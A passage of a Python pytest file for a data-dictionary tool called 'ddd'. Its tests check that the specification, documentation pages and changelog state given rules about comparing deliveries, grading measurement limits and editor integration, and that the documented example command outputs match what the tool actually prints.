            "renamed, it is ``renamed-read-object``, given a condition or another one "
            "``narrowed-condition``, and turned ``volatile`` ``changed-interface``, each an error",
            "and the limits of a measurement it widens are ``widened-limits`` and those it narrows "
            "``narrowed-read-limits``",
            "and every other grade of an object nobody reads",
        ):
            assert said in page, said
        assert "So a supplier's gate grades a removal by what one file can know" not in page


class TestOneVerdictOnOnePairWhoeverAsks:
    """``ddd compare``, ``ddd check --baseline`` and the Compare tab ask one function, and the
    tab counts the open project's own errors in its verdict as the commands do."""

    def test_the_specification_says_the_three_give_one_pair_one_verdict(self) -> None:
        flat = flattened(SPEC)
        assert (
            "`ddd compare`, `ddd check --baseline` and the Compare tab of `ddd gui` give one "
            "pair one verdict, since they ask one function"
        ) in flat
        assert "the tab counts the open project's own errors in it as the commands do" in flat
        assert "and says how many the project has of its own" in flat

    def test_the_comparison_page_says_the_same(self) -> None:
        flat = flattened(COMPARING_DELIVERIES)
        assert "One pair gets one verdict, whoever asks." in flat
        assert (
            "whether it is the candidate's own, one carried over from the baseline, or the "
            "comparison's"
        ) in flat
        assert "and its answer says how many the project has of its own" in flat

    def test_the_guide_no_longer_keeps_the_projects_errors_out_of_the_tab(self) -> None:
        """What the Compare tab's verdict counts, read on ``docs/gui.rst``."""
        flat = flattened(GUI_GUIDE)
        assert "Its verdict is the one ``ddd compare`` exits on" in flat
        assert "the project's own errors count in it" in flat
        assert "the answer says how many errors the project has of its own" in flat
        assert "take no part in it" not in flat

    def test_the_command_line_page_does_not_promise_a_supplier_more_than_the_gate_holds(
        self,
    ) -> None:
        flat = flattened(COMMAND_LINE_INTERFACE)
        assert (
            "an output a component drops, renames, puts under a new condition or turns "
            "``volatile`` fails that gate, whoever reads it"
        ) in flat
        assert "and the limits of a measurement it widens are warned of" in flat
        assert "and one whose limits it widens is warned of" not in flat
        assert "an input it stops reading does not" in flat


class TestLimitsAreGradedByTheDirectionDataFlows:
    """A measurement's limits are what the producer states for its readers, so on one somebody
    reads it is the widening that can break them. ``widened-limits`` is the warning,
    ``narrowed-read-limits`` the information, and calibration data keeps its grades."""

    HOMES: ClassVar[dict[str, str]] = {
        "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
        "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
        "SPEC.md": SPEC,
    }

    def test_the_registry_grades_each_id_once(self) -> None:
        assert CHECKS["widened-limits"].default_severity is Severity.WARNING
        assert CHECKS["narrowed-read-limits"].default_severity is Severity.INFO
        assert CHECKS["narrowed-limits"].default_severity is Severity.WARNING
        for name in ("widened-limits", "narrowed-read-limits"):
            assert CHECKS[name].comparison
        assert CHECKS["narrowed-limits"].description.endswith(
            "widened-limits or narrowed-read-limits instead"
        )

    def test_every_page_lists_both_ids(self) -> None:
        for name, text in self.HOMES.items():
            for check in ("widened-limits", "narrowed-read-limits"):
                assert check in flattened(text), (name, check)

    def test_the_specification_grades_limits_by_the_direction_the_data_flows(self) -> None:
        flat = flattened(SPEC)
        assert "Limits **shall** be graded by the direction the data flows" in flat
        assert "so widening them **shall** be `widened-limits`, a warning" in flat
        assert "narrowing them **shall** be `narrowed-read-limits`, an information" in flat
        assert "A range that moved both ways is a widening." in flat
        assert "A measurement nobody reads has no reader to promise anything to" in flat
        assert "so widening its limits **shall** be silent" in flat
        assert "Widening a limit **shall** be silent" not in flat

    def test_the_comparison_page_says_a_widened_measurement_is_what_a_reader_can_trip_over(
        self,
    ) -> None:
        flat = flattened(COMPARING_DELIVERIES)
        assert "A measurement somebody reads is the other way round." in flat
        assert "Widening them is therefore ``widened-limits``, a warning" in flat
        assert "Narrowing them is ``narrowed-read-limits``, an information" in flat
        assert 'turns into "cannot replace"' in flat
        assert "there is nothing a calibration dataset can trip over" in flat
        assert "nothing a consumer or a calibration dataset can trip over" not in flat

    def test_the_check_reference_says_where_the_silence_holds(self) -> None:
        flat = flattened(CONSISTENCY_CHECKS)
        assert "this is the grade of calibration data and of a measurement nobody reads" in flat

    def test_the_check_reference_tells_a_project_that_relaxed_narrowed_limits_what_to_relax(
        self,
    ) -> None:
        flat = flattened(CONSISTENCY_CHECKS)
        assert (
            "A project that relaxed ``narrowed-limits`` for a measurement a component reads "
            "relaxes ``narrowed-read-limits`` and ``widened-limits`` instead"
        ) in flat

    def test_the_faq_says_the_direction_depends_on_the_flow(self) -> None:
        faq = flattened(PAGES["docs/faq.rst"])
        assert "``widened-limits`` is a warning on a measurement a component reads" in faq
        assert "the other way round for a measurement a component reads" in faq

    # The blocks of the comparison page that show a run of ``examples/pressure``, each with
    # the edit of the working tree that block says it ran on (``None``: the tree as shipped).
    # A block is held to its own run as a whole - findings, summary and verdict - and not to
    # a line that is somewhere on the page, because the same finding is shown in several.
    RUNS: ClassVar[dict[str, str | None]] = {
        "ddd check examples/pressure/release/pressure.ddd.json": None,
        "ddd check examples/pressure/work/pressure.ddd.json": None,
        "ddd compare examples/pressure/release/PressureLoop-1.4.0.json "
        "examples/pressure/work/pressure.ddd.json": None,
        "ddd compare examples/pressure/release/PressureLoop-1.4.0.json "
        "examples/pressure/work/pressure.ddd.json  # the candidate without FilterGain": "no-gain",
        "ddd check examples/pressure/work/pressure.ddd.json "
        "--baseline examples/pressure/release/PressureLoop-1.4.0.json  "
        "# the candidate also reading ValvePosition": "position",
        "ddd compare examples/pressure/release/PressureLoop-1.4.0.json "
        "examples/pressure/work/pressure.ddd.json  "
        "# FilterGain's limits narrowed to 0 .. 0.5 instead": "gain-limits",
        "ddd check examples/pressure/work/pressure.ddd.json  "
        "# PressureRaw rescaled to a factor of 0.01 instead": "rescaled",
        "ddd compare examples/pressure/release/PressureLoop-1.4.0.json "
        "examples/pressure/work/pressure.ddd.json  "
        "# PressureRaw rescaled to a factor of 0.01 instead": "rescaled",
        "ddd compare examples/pressure/release/PressureLoop-1.4.0.json "
        "examples/pressure/work/pressure.ddd.json  # the candidate renamed AirLoop": "airloop",
        "ddd compare examples/pressure/release/PressureLoop-1.4.0.json "
        "examples/pressure/work/pressure.ddd.json -W widened-limits=ignore "
        "-W narrowed-read-limits=ignore -W added-object=ignore": None,
    }

    @staticmethod
    def edit_component(tree: Path, name: str, change: Any) -> None:
        path = tree / "examples" / "pressure" / "work" / "components" / f"{name}.ddd.json"
        data = json.loads(path.read_text(encoding="utf-8"))
        change(data["component"]["interface"])
        path.write_text(json.dumps(data, indent=2), encoding="utf-8")

    def tree_for(self, tmp_path: Path, scenario: str | None) -> None:
        """Copy the example, dump the release as the page does, then apply the scenario."""
        shutil.copytree(ROOT / "examples" / "pressure", tmp_path / "examples" / "pressure")
        release = tmp_path / "examples" / "pressure" / "release"
        work = tmp_path / "examples" / "pressure" / "work"
        assert (
            main(
                [
                    "dump",
                    str(release / "pressure.ddd.json"),
                    "-o",
                    str(release / "PressureLoop-1.4.0.json"),
                ]
            )
            == EXIT_OK
        )
        if scenario is None:
            return
        # Every other scenario is the release with one edit, as the page's "suppose" says.
        if scenario not in ("position", "airloop"):
            shutil.rmtree(work)
            shutil.copytree(release, work, ignore=shutil.ignore_patterns("PressureLoop-1.4.0.json"))

        def named(interface: list[dict[str, Any]], name: str) -> dict[str, Any]:
            return next(e["definition"] for e in interface if e["definition"]["name"] == name)

        def rescale(interface: list[dict[str, Any]]) -> None:
            for entry in interface:
                if entry["definition"]["name"] == "PressureRaw":
                    entry["definition"]["conversion"] = {"factor": 0.01}
                    entry["definition"]["limits"] = {"min": 0, "max": 250}

        if scenario == "no-gain":
            self.edit_component(
                tmp_path,
                "sensor",
                lambda i: i.remove(next(e for e in i if e["definition"]["name"] == "FilterGain")),
            )
        elif scenario == "gain-limits":
            self.edit_component(
                tmp_path, "sensor", lambda i: named(i, "FilterGain")["limits"].update(max=0.5)
            )
        elif scenario == "rescaled":
            for component in ("sensor", "controller"):
                self.edit_component(tmp_path, component, rescale)
        elif scenario == "airloop":
            path = work / "pressure.ddd.json"
            path.write_text(
                path.read_text(encoding="utf-8").replace("PressureLoop", "AirLoop"),
                encoding="utf-8",
            )
        else:
            assert scenario == "position"
            self.edit_component(
                tmp_path,
                "actuator",
                lambda i: i.append(
                    {
                        "scope": "input",
                        "definition": {**dict(named(i, "SupplyVoltage")), "name": "ValvePosition"},
                    }
                ),
            )

    def test_every_block_of_the_comparison_page_that_shows_a_run_is_what_the_command_prints(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """Each block, as a whole: the findings, the summary line and the verdict line."""
        blocks: dict[str, list[str]] = {}
        lines = COMPARING_DELIVERIES.splitlines()
        for number, line in enumerate(lines):
            if not line.startswith("   $ ddd ") or " > " in line:
                continue
            shown: list[str] = []
            for following in lines[number + 1 :]:
                if not following.startswith("   ") or following.startswith("   $ "):
                    break
                shown.append(following[3:])
            blocks.setdefault(line[5:], []).append("\n".join(shown))
        held = 0
        for command, scenario in self.RUNS.items():
            assert command in blocks, command
            shutil.rmtree(tmp_path / "examples", ignore_errors=True)
            self.tree_for(tmp_path, scenario)
            monkeypatch.chdir(tmp_path)
            capsys.readouterr()
            main(shlex.split(command.split("  #")[0])[1:])
            captured = capsys.readouterr()
            printed = (captured.out + captured.err).rstrip("\n")
            for shown_text in blocks[command]:
                assert printed == shown_text, command
                held += 1
        assert held == 10
        assert "Five findings for five changes." in flattened(COMPARING_DELIVERIES)


class TestWhatThePagesSayOfTheNineSmallerVerdicts:
    """Each sentence the pages gained for the nine findings of the branch's last task, held where
    it is said: the grade of ``missing-producer`` in a dump, what reaches a baseline and what
    does not, what a file must state to be a delivery, and the order a member's change is told."""

    DICTIONARY = PAGES["docs/data_dictionary.rst"]

    def test_a_shape_is_told_with_the_sizes_its_constants_give(self) -> None:
        assert (
            "that shape is told with the size each constant gives, `[N=8] != [N=4]`"
        ) in flattened(SPEC)
        assert (
            "A dimension a constant names is told with the size the constant gives, "
            "``[N=8] != [N=4]``"
        ) in flattened(COMPARING_DELIVERIES)

    def test_an_object_that_lost_its_producer_is_missing_producer_and_said_once(self) -> None:
        spec = flattened(SPEC)
        assert (
            "- `missing-producer`: an object or a structured variable had a producer in the "
            "baseline, and the candidate, given as a dumped dictionary, has a component that "
            "still reads it and none that produces it"
        ) in spec
        assert "with its one severity and under the run's own `-W`" in spec
        assert "and it is said in place of that pair's `changed-owner`, being the one fact" in spec
        assert "An object with no producer on both sides is no change the comparison makes" in spec
        assert "a dictionary carries no mark of which a dump is" in spec
        assert "An input that arrived with no producer is `added-object` alone" in spec
        assert (
            "A candidate given as a description has it said by its analysis, and `changed-owner` "
            "is not said beside it there either"
        ) in spec
        assert "which a delivery comparison says as `missing-producer` of a candidate whose" in spec
        pages = flattened(COMPARING_DELIVERIES)
        assert (
            "an object that lost its producer while a component still reads it is "
            "``missing-producer``, an error, as ``ddd check`` says of the same description"
        ) in pages
        assert "said in place of that pair's ``changed-owner``, being the one fact" in pages
        assert "``-W missing-producer=ignore`` relaxes it as it relaxes the check" in pages
        assert "An object with no producer on both sides is no change the comparison makes" in pages
        assert "two dumps of one component read alone hold its inputs so" in pages
        assert "an input that arrived with no producer is an ``added-object`` and no more" in pages
        assert "has it said by its analysis, with no ``changed-owner`` beside it" in pages
        assert "lost the producer of while a component still reads it" in flattened(
            CONSISTENCY_CHECKS
        )
        assert "``ddd compare`` says ``missing-producer`` of such an object" in flattened(
            self.DICTIONARY
        )
        assert "in a candidate dump when the baseline had a producer for it" in flattened(
            self.DICTIONARY
        )

    def test_the_floor_does_not_reach_a_producer_the_baseline_had(self) -> None:
        spec = flattened(SPEC)
        assert (
            "The one exception is the floor of `ddd check --standalone`, which silences that "
            "analysis for what a component read alone was never shown and does not reach a "
            "producer the baseline had"
        ) in spec
        assert ("the comparison then says it, once, as an error whatever the floor says") in spec
        assert "and a project's own `-W missing-producer=ignore` still silences it" in spec
        assert (
            "and what fails the gate for a component that turns an output into an input"
        ) in spec
        assert "the gate's own for a component that drops an output" not in spec
        pages = flattened(COMPARING_DELIVERIES)
        assert (
            "The one exception is the floor of ``ddd check --standalone``, which silences that "
            "analysis for what a component read alone was never shown and does not reach a "
            "producer the baseline had"
        ) in pages
        assert "the comparison then says it, once, as an error whatever the floor says" in pages
        assert "what makes a component that turns an output into an input fail that gate" in pages
        assert "what makes a component that drops an output fail that gate" not in pages
        assert "and a project's own ``-W missing-producer=ignore`` still silences it" in pages

    def test_the_check_reference_says_the_floor_does_not_reach_a_producer_the_baseline_had(
        self,
    ) -> None:
        """The row of ``missing-producer`` names both candidates the comparison says it of, and
        the paragraph on ``--standalone`` no longer says the option touches nothing else."""
        reference = flattened(CONSISTENCY_CHECKS)
        assert (
            "and so does ``ddd check --baseline --standalone`` of an output the component turned "
            "into an input, as an error whatever the floor says, since the floor does not reach "
            "a producer the baseline had; a project's own ``-W missing-producer=ignore`` still "
            "silences it"
        ) in reference
        assert (
            "and touches nothing else of the analysis, so everything DDD can decide from the file "
            "in front of it is still reported"
        ) in reference
        assert (
            "Beside ``--baseline``, a producer the candidate lost is said by the comparison "
            "instead, as an error the floor does not reach (``missing-producer`` below)."
        ) in reference
        assert "and touches nothing else, so" not in reference

    def test_a_broken_baseline_withholds_nothing_of_the_candidates(self) -> None:
        spec = flattened(SPEC)
        assert "and its renames are written, whatever errors the baseline carries" in spec
        assert "a broken baseline withholds nothing of the candidate's" in spec
        assert (
            "and one that could not be read at all, which leaves nothing to compare, still lets "
            "the candidate's findings be reported"
        ) in spec
        assert (
            "When the baseline carries an error, the comparison is made and the verdict is a "
            "refusal; when a side cannot be read, no verdict is printed"
        ) in spec
        pages = flattened(COMPARING_DELIVERIES)
        assert "a broken baseline withholds nothing of the candidate's" in pages
        assert (
            "A baseline that cannot be read at all is a different matter: there is nothing to "
            "compare, so no verdict is printed, and what the candidate has of its own is "
            "reported all the same"
        ) in pages
        assert (
            "has no dictionary to compare with: no verdict is printed and no renames file is "
            "written, while the candidate's own findings are still reported"
        ) in pages
        assert "the comparison is made, the errors are reported beside it and the verdict" in pages
        assert "under the project's own policy" in pages

    def test_a_relaxation_reaches_a_description_baseline_and_a_promotion_does_not(self) -> None:
        spec = flattened(SPEC)
        assert "under neither `--strict` nor the promotions of the `-W` of this run" in spec
        assert (
            "What does reach it is the relaxations of the project's `-W`, an override grading a "
            "check below the grade it has by default"
        ) in spec
        assert (
            "a plugin's check, whose grade is not known until its plugin is loaded, only as "
            "`ignore`"
        ) in spec
        assert "a project that builds with `-W missing-producer=ignore` can compare its branch" in (
            spec
        )
        assert (
            "The Compare tab reads it under the relaxations that every build record of the "
            "project makes"
        ) in spec
        pages = flattened(COMPARING_DELIVERIES)
        assert "This run's ``-W`` reaches it in one direction only. A promotion does not" in pages
        assert "``--strict`` does not reach it either" in pages
        assert "A relaxation does: ``-W missing-producer=ignore`` is a project deciding" in pages
        assert "Only a lower grade than the check has by default is a relaxation" in pages
        assert "a check one of them does not relax is not relaxed" in pages
        assert ("so a ``-W`` of it reaches the baseline as ``ignore`` alone") in pages
        assert (
            "A promotion of this run does not make one of them an error, and a ``-W`` that "
            "relaxes the check relaxes it"
        ) in pages
        assert "The relaxations of that policy reach a baseline given as a project" in flattened(
            CONSISTENCY_CHECKS
        )

    def test_the_pages_say_per_side_what_ddd_compare_does_with_a_component_file(self) -> None:
        spec = flattened(SPEC)
        assert (
            "`ddd compare` has no `--standalone` of its own: a component file given as the "
            "baseline is read under that floor, as above, and one given as the candidate is read "
            "as a project's file is, an input nobody in it produces being its own error"
        ) in spec
        assert (
            "Two versions of a component with inputs are therefore compared with "
            "`ddd check --baseline --standalone`, the command that takes the option"
        ) in spec
        pages = flattened(COMPARING_DELIVERIES)
        assert (
            "``ddd compare`` has no ``--standalone``. It reads a component file given as the "
            "baseline under the floor"
        ) in pages
        assert (
            "a component file given as the candidate it reads as a project's file is read, so "
            "that an input nobody in the file produces is an error of the candidate"
        ) in pages
        assert (
            "A supplier comparing two versions of a component with inputs therefore uses "
            "``ddd check --baseline --standalone``, the command that takes the option"
        ) in pages

    def test_null_against_explicit_zeros_is_no_change(self) -> None:
        assert (
            'An object stating no `init` stores zeros, so adding `0`, `[0, 0]` or `""` to one '
            "that had none moves no byte and is no change, in either direction"
        ) in flattened(SPEC)
        assert (
            "An object stating no initial value stores zeros, so adding ``0``, ``[0, 0]`` or "
            '``""`` to one that had none moves no byte and is no change, in either direction'
        ) in flattened(COMPARING_DELIVERIES)

    def test_a_json_holding_only_a_name_is_no_delivery(self) -> None:
        spec = flattened(SPEC)
        assert "is no delivery, and is refused on either side in those words" in spec
        assert "a file stating neither it, nor `project`, nor `component`" in spec
        assert "is no delivery and is refused as such" in flattened(self.DICTIONARY)
        assert "is no delivery, and is refused on either side in those words" in flattened(
            COMPARING_DELIVERIES
        )

    def test_a_members_change_is_told_per_path_in_numeric_order(self) -> None:
        assert (
            "A member's own change is told at every path that reaches it, and the paths are in "
            "the order `ddd list` gives them, an index counted as a number"
        ) in flattened(SPEC)
        assert "sorted by `to` with an index counted as a number" in flattened(SPEC)
        assert "A member's own change is reported at every path that reaches it" in flattened(
            COMPARING_DELIVERIES
        )
        assert "``[2]`` before ``[10]``, as are the removals, the additions and the entries" in (
            flattened(COMPARING_DELIVERIES)
        )


def test_the_guide_says_which_hosts_ddd_gui_takes() -> None:
    """``ddd gui --host`` takes ``127.0.0.1``, ``0.0.0.0`` or a name resolving to either, and
    refuses any other (12:M5, 9:M8), as its ``--help`` says (``tests/test_gui_server.py``), read
    on ``docs/gui.rst``, which lists the options."""
    flat = flattened(GUI_GUIDE)
    assert "``--host 0.0.0.0`` listens beyond this computer for a container" in flat
    assert (
        "``--host`` takes that address, the default ``127.0.0.1`` or a name resolving to either, "
        "and refuses any other." in flat
    )


def test_the_pages_say_what_the_options_refuse_and_how_a_renames_file_is_written() -> None:
    """9:M9, 9:M10, 19:M13 and R106: the empty path, a directory as ``-o``, ``ddd gui``'s three
    refusals, the staged ``--renames`` file and the overrides of a baseline run whose project
    was not read."""
    for text, tick in ((flattened(SPEC), "`"), (flattened(COMMAND_LINE_INTERFACE), "``")):
        assert "names no path and is refused by the parser" in text
        assert f"is refused in the tool's own words, {tick}-o names a directory{tick}" in text
        assert f"a {tick}-b{tick} naming no directory, a {tick}-b{tick} naming a file" in text
        assert "a build directory the first configure has not made yet is left out" in text
        assert "its directory is made, it is staged beside its target and renamed" in text
        assert "whose project could not be opened" in text


class TestAMultiFileEditIsPreviewed:
    """10:I11. An edit reaching two files or more is sent marked for confirmation to a client that
    announced both capabilities, so the reader sees it first and may leave a file out, which
    applies it in part."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "An edit reaching two files or more, a rename's or a quick fix's, is sent marked "
                "`needsConfirmation` to a client that announced both `documentChanges` and "
                "`changeAnnotationSupport`, so that the client shows it before applying and "
                "saving it. The reader can then leave a file out of the edit, which applies it "
                "in part, by the reader's choice; a client that announced only one of the two "
                "is sent the edit unmarked, and applies it at once.",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "An edit reaching two files or more, a rename's or a quick fix's, is sent marked "
                "``needsConfirmation`` to a client that announced both ``documentChanges`` and "
                "``changeAnnotationSupport``, so that the client shows it before applying and "
                "saving it. The reader can then leave a file out of the edit, which applies it "
                "in part, by the reader's choice; a client that announced only one of the two "
                "is sent the edit unmarked, and applies it at once.",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_a_multi_file_edit_is_previewed(self, page: str) -> None:
        text, phrases = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    def test_the_module_says_what_marks_the_preview(self) -> None:
        said = flattened((ROOT / "src" / "ddd" / "lsp" / "edits.py").read_text(encoding="utf-8"))
        assert (
            "marks a multi-file code action ``needsConfirmation`` for a client that announced it"
            in said
        )
        assert "a client shows a multi-file code action in a preview first" not in said


class TestWhatArrivesTogetherIsCheckedTogether:
    """10:I12. Opens, saves and watched changes that arrive together are checked together, each
    project once, before the next request is answered and never waiting for what has not been
    sent."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "Opens, saves and watched changes that arrive together are checked together, "
                "each project once for all of them: the server checks the documents they name "
                "once it has handled every message already waiting behind the first of them, and "
                "before it answers a request that came after them, never waiting for a message "
                "not yet sent. A save and the change the client's watcher reports for it, "
                "arriving together, are one analysis of the project however many of its "
                "documents are open.",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "Opens, saves and watched changes that arrive together are checked together, "
                "each project once for all of them: the server checks the documents they name "
                "once it has handled every message already waiting behind the first of them, and "
                "before it answers a request that came after them, never waiting for a message "
                "not yet sent. A save and the change the editor's watcher reports for it, "
                "arriving together, are one analysis of the project however many of its "
                "documents are open.",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_arrives_together_is_checked_together(self, page: str) -> None:
        text, phrases = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestWhatAHoverSaysOfWhoWritesAndReadsIt:
    """10:M4. A hover says who writes a data object and who reads it in every project holding the
    file, each component named once, and names under a sentence saying that nothing writes it or
    that nothing reads it every file of those projects that did not load."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...], tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "A hover on a data object says who writes it and who reads it in every project "
                "holding the file, each component named once: an object a component linked into "
                "two images writes is read by the readers of both, and one two components write "
                "is written by both. Where it says that no component produces the object, or that "
                "none reads it, it names under that sentence every file of those projects that did "
                "not load, since what such a file declares is in no project's answer.",
                "Where a plugin stops the analysis of a project holding the file, the hover names "
                "that project under who writes the object and who reads it - by the image its "
                "build record names, or by its description in the workspace folder where none "
                "does - since what that project says of either is in no answer.",
            ),
            (),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "the limits derived from a datatype and a conversion nobody wrote down, who writes "
                "it and who reads it in every project holding the file, what an enum's numbers "
                "are called,",
                "A component linked into two images is in two projects, and a variable it writes "
                "is read by the readers of both: the hover names each component once, and both "
                "components where two write one variable. Where it says that no component "
                "produces the variable, or that none reads it, it names under that line every "
                "file of those projects that did not load, since what such a file declares is in "
                "no project's answer.",
                "Where a plugin stops the analysis of a project holding the file, the hover names "
                "that project under the line - by its image, or by its description where no build "
                "record names one - since who writes the variable there, and who reads it, is in "
                "no answer.",
            ),
            ("its producer and its consumers",),
        ),
        "editors/vscode/README.md": (
            (ROOT / "editors" / "vscode" / "README.md").read_text(encoding="utf-8"),
            (
                "limits derived from a datatype and a conversion, who writes it and who reads it "
                "in every image holding the file, what an enum's numbers mean,",
                "Where a plugin stops the analysis of one of the images holding the file, the "
                "hover names that image, since who writes and reads the variable there is not "
                "counted.",
            ),
            ("who writes it and who reads it, what an enum's numbers mean",),
        ),
    }
    """Each page, what it says now, and what it said before of a hover's writers and readers."""

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_a_hover_speaks_for_every_project_holding_the_file(
        self, page: str
    ) -> None:
        text, phrases, stale = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in stale:
            assert phrase not in said, f"{page} still says: {phrase!r}"


class TestWhichSpellingAFilesFindingsGoOutUnder:
    """10:M5. A file's findings are on screen under one spelling at a time: published under its
    resolved path before the client opened it under another, they are withdrawn there when they go
    out under the client's, where they stayed on screen for good."""

    SAID: ClassVar[dict[str, tuple[str, str]]] = {
        "SPEC.md": (
            SPEC,
            "A file's findings are published under one spelling at a time: a file whose findings "
            "went out under its resolved path before the client opened it has them withdrawn "
            "there once they go out under the client's spelling, since nothing publishes under "
            "the first again.",
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            "A file's findings are on screen under one spelling at a time: published under its "
            "resolved path before it was opened, they are withdrawn there once they go out under "
            "the spelling it was opened with.",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_a_file_s_findings_go_out_under_one_spelling(self, page: str) -> None:
        text, phrase = self.SAID[page]
        assert phrase in flattened(text), f"{page} no longer says: {phrase!r}"


class TestWhatACheckWithdraws:
    """10:I1. A check withdraws the findings of a file it reports on and finds nothing wrong with,
    and of a file a run from the same place reported on the last time and no run reports on now:
    a component taken out of its project's ``includes`` kept its findings for the session. Any
    other file keeps its own, since a check of another project says nothing of it."""

    SAID: ClassVar[dict[str, tuple[str, str]]] = {
        "SPEC.md": (
            SPEC,
            "A check withdraws the findings of every file a run of it reports on and finds nothing "
            "wrong with, and of every file that a run from the same place - a build's project, a "
            "description above a document, a document read alone - reported on the last time and "
            "that no run reports on now: a component taken out of its project's `includes` is no "
            "longer the project's, and `ddd check` no longer reports on it. Any other file keeps "
            "its findings:",
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            "A check withdraws the findings of every file a run of it reports on and finds nothing "
            "wrong with, and of every file that a run from the same place - a build's project, a "
            "description above a document, a document read alone - reported on the last time and "
            "that no run reports on now: a component taken out of its project's ``includes`` is no "
            "longer the project's, and ``ddd check`` no longer reports on it. Any other file keeps "
            "its findings:",
        ),
        "CHANGELOG.md": (
            CHANGELOG,
            "A check now withdraws the files a run of it reports on and finds nothing wrong with, "
            "and the files a run from the same project or document reported on the last time and "
            "no run reports on now: a component taken out of its project's `includes` leaves the "
            "screen, as it leaves what `ddd check` reports.",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_a_check_withdraws(self, page: str) -> None:
        text, phrase = self.SAID[page]
        assert phrase in flattened(text), f"{page} no longer says: {phrase!r}"


class TestTheEditorsMigrationsAreNamed:
    """Two editor entries said there was nothing to migrate beside steps they ask: a unit's rename
    refused over images sharing a units file that only one of them lists the new unit in, and a
    fix no longer offered under a buffer that moved, or where Rename Symbol refuses the unit's
    rename. Each names its step, and the opening lists it under its entry's lead."""

    MIGRATIONS: ClassVar[dict[str, tuple[str, str]]] = {
        "A unit's rename is made over every image it reaches, or refused, naming the file.": (
            "Migrating costs a step where the images a rename reaches share a units file and only "
            "one of them lists the unit renamed onto: the unit is listed in both or in neither, as "
            "the refusal says, and the rename asked again.",
            '"A unit\'s rename is made over every image it reaches, or refused, naming the file": '
            "where the images it reaches share a units file and only one of them lists the unit "
            "renamed onto, the unit is listed in both or in neither, and the rename asked again.",
        ),
        "A fix is offered once across the images it reaches, and not past a buffer that moved.": (
            "Migrating costs a step where a fix is now not offered: a buffer that moved a "
            "declaration the fix writes is saved, and where the fix that respells an unknown unit "
            "is withheld because Rename Symbol is refused, an unsaved document of a project it "
            "reaches among the reasons, the step that refusal names is taken; the fix is then "
            "offered again.",
            '"A fix is offered once across the images it reaches, and not past a buffer that '
            'moved": a buffer that moved a declaration a fix writes is saved, and where the fix '
            "that respells an unknown unit is withheld because Rename Symbol is refused, the step "
            "that refusal names is taken, and the fix is offered again.",
        ),
    }

    @pytest.mark.parametrize("lead", sorted(MIGRATIONS))
    def test_the_entry_names_its_migration_and_the_opening_lists_it(self, lead: str) -> None:
        said = flattened(CHANGELOG)
        start = said.index(f"**{lead}**")
        entry = said[start : said.index(" * **", start)]
        migration, item = self.MIGRATIONS[lead]
        assert migration in entry
        assert "Nothing to migrate" not in entry
        assert item in said[: said.index("## 0.11.0")]


class TestWhereAnOpenDocumentsFindingsAreDrawn:
    """10:M6. The findings are the disk's, and an open document's are drawn in its text as the
    client holds it, around the key where that text no longer holds it, and over the item a list
    holds at the key's place in it."""

    SAID: ClassVar[dict[str, tuple[str, str]]] = {
        "SPEC.md": (
            SPEC,
            "An open document's findings are drawn in that text as well: over the key a finding "
            "is about where the text holds it, over the nearest key around it that the text holds "
            "where it does not, and at the top of a text that is not json - the place read from "
            "that text, and never from the file on disk. A finding names its key by its place in "
            "the file, so where unsaved changes put another item at that place of a list - a "
            "declaration typed above the one it is about - the finding is drawn over that item "
            "until the file is saved. A document closed without saving, its findings drawn in a "
            "text whose lines are not its file's, is checked again, and they are drawn where the "
            "file holds their keys.",
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            "The findings are the disk's, and an open document's are drawn in its text as the "
            "editor holds it: over the key a finding is about where the unsaved buffer holds it, "
            "over the nearest key around it that the buffer holds where it does not, and at the "
            "top of a buffer that is not json. A finding names its key by its place in the file, "
            "so a declaration typed above the one it is about, in the same list, takes the "
            "finding's place until the file is saved. A document closed without saving, its "
            "findings drawn in a buffer whose lines are not its file's, is checked again, and they "
            "are drawn where the file holds their keys.",
        ),
        "CHANGELOG.md": (
            CHANGELOG,
            "A document closed without saving, its findings drawn in a buffer whose lines are not "
            "its file's, is checked again, so that they are drawn where the file holds their keys,",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_where_an_open_document_s_findings_are_drawn(self, page: str) -> None:
        text, phrase = self.SAID[page]
        assert phrase in flattened(text), f"{page} no longer says: {phrase!r}"


EXTENSION = ROOT / "editors" / "vscode"
"""The VS Code extension: a launcher for the server, its manifest beside its sources."""


def extension_setting(name: str) -> str:
    """The description the extension's manifest gives the setting ``name``, as VS Code shows it."""
    manifest = json.loads((EXTENSION / "package.json").read_text(encoding="utf-8"))
    return manifest["contributes"]["configuration"]["properties"][name]["markdownDescription"]


def option_help(command: str, option: str) -> str:
    """The help ``ddd <command> --help`` prints for ``option``, before argparse wraps it."""
    commands = next(
        action
        for action in _build_parser()._actions
        if isinstance(action, argparse._SubParsersAction)
    )
    return next(
        action.help or ""
        for action in commands.choices[command]._actions
        if option in action.option_strings
    )

